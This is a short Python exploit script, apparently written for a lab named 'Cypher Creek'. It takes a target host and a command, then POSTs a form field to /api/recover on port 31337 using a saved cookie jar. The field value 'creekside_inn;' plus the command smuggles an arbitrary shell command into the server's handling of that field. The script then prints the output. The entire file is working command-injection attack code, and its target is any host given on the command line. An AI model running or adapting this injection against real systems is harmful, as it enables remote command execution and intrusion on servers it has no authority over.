"""Envia um comando pelo formulário de recuperação do laboratório Cypher Creek."""

import argparse
import http.cookiejar
import urllib.parse
import urllib.request


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("target")
    parser.add_argument("command")
    parser.add_argument("--cookie", default="cookies.txt")
    args = parser.parse_args()

    jar = http.cookiejar.MozillaCookieJar(args.cookie)
    jar.load(ignore_discard=True)
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    data = urllib.parse.urlencode({"household": "creekside_inn;" + args.command}).encode()
    request = urllib.request.Request(
        f"http://{args.target}:31337/api/recover", data=data
    )
    print(opener.open(request, timeout=15).read().decode())


if __name__ == "__main__":
    main()
